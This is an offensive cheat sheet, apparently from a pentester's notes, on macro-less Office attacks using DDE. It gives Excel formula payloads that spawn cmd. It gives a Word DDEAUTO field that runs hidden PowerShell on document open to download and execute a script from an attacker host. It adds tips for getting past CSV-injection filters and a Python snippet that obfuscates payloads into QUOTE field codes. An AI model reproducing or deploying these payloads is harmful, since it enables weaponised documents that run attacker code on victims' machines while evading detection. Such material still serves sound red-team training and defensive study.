# Office and Macros



### DDE (Dynamic Data Exchange) protocol - No macros

- Used moslty to circumvent macros disablement.

- Supported by most office suits like microsodt,libreoffice etc.

- Enabled in excel but disabled in ms word by default.

- The caveat is that it opens a dialog box for user prompt ,with a cautious message.


- In Excel the payload can be inserted in the form of a `formula` inside a cell.

```
=MSEXCEL|'\..\..\..\Windows\System32\cmd.exe /c calc.exe'!''
=DDE("cmd";"/C calc";"__DdeLink_60_870516294")    # heavily signatured together with `DDEAUTO`  
=cmd|' /C calc'!A0
```




- In word (and also outlook ,calendar etc.) you do:

```
Insert-> Quick Parts-> Field

Choose Formula in  Field Names
	

Put the following to Toggle Field Codes:

{ DDEAUTO c:\\Windows\\System32\\cmd.exe "/k powershell.exe -NoP -sta -NonI -W Hidden $e=(New-Object System.Net.WebClient).DownloadString('http://evilserver.ninja/pp.ps1');powershell -e $e "}
```

- DDEAUTO executes upon document opening.

#### Bypass Defences

- If the attack path requires the data to be injected through something like a csv export functionality, but there are mitigations:
    - Instead of `=` , `@` or `+` or `-` might work.

- Also you can mask your payload with [QUOTE]() field

- First translate the payload to ordinal

```python
print("Converts a string to the {QUOTE} Field code")
st = raw_input("String to convert: ")
v = map(lambda y: "%s"%ord(y),st)
print("{ QUOTE %s }"%' '.join(v))
```

- Then use:

```
{SET C "{QUOTE 67 58 92 92 ...} "}
{DDE {REF C}  "a"}
```

#### Metasploit 

- `exploit/windows/fileformat/office_dde_delivery`

- .rtf or .word files


#### Resources

[jamesKetle  comma-separated-vulnerabilities](http://web.archive.org/web/20171228031338/https://www.contextis.com/blog/comma-separated-vulnerabilities)

[sentinelone  malware-embedded-microsoft-office-documents-dde-exploit-macroless ](https://www.sentinelone.com/blog/malware-embedded-microsoft-office-documents-dde-exploit-macroless/?utm_content=blog&utm_source=https%3A%2F%2Fwww.google.com%2F&utm_medium=organic-search)

[https://pentestlab.blog](https://pentestlab.blog/2018/01/16/microsoft-office-dde-attacks/)

[https://medium.com/red-team/dde-payloads-16629f4a2fcd](https://medium.com/red-team/dde-payloads-16629f4a2fcd)

[https://sensepost.com/blog/2017/macro-less-code-exec-in-msword/](https://sensepost.com/blog/2017/macro-less-code-exec-in-msword/)